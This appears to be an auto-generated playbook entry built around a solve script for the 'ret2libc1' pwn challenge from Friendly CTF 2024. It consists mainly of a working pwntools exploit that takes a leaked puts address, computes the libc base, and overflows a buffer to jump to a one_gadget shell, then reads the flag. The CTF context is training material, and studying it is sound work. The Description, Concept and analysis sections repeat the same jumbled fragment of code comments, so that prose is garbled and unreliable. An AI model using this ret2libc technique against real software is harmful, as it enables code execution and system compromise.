# ret2libc1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FC41456AC877065`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/ret2libc1/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2libc1/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

manually automated onegadget_offset=0xebd43 puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset onegadget=libc.address+onegadget_offset

## Concept

manually automated onegadget_offset=0xebd43 puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset onegadget=libc.address+onegadget_offset

## Objective

Use the documented ret2libc1 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- ret2libc1
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

manually automated onegadget_offset=0xebd43 puts_offset=libc.symbols["puts"] libc.address=puts_address-puts_offset onegadget=libc.address+onegadget_offset

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ret2libc1

Run the documented ret2libc1 script with challenge-specific values.

```python
from pwn import *

p=remote("localhost",10001)
libc=ELF("./libc.so.6")

p.recvuntil("address of puts in libc : ")
leak=p.recvline()[:-1]  # remove newline
puts_address=int(leak,16)

#manually
puts_offset=0x0000000000080e50
libc_base=puts_address-puts_offset
onegadget_offset=0xebd43
onegadget=libc_base+onegadget_offset

#automated
#onegadget_offset=0xebd43
#puts_offset=libc.symbols["puts"] 
#libc.address=puts_address-puts_offset
#onegadget=libc.address+onegadget_offset

p.sendline(b"a"*0x10+p64(0x0000000000404800)+p64(onegadget)) # one_gadgets dont always work

p.sendline("cat flag.txt")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/ret2libc1/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2libc1/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
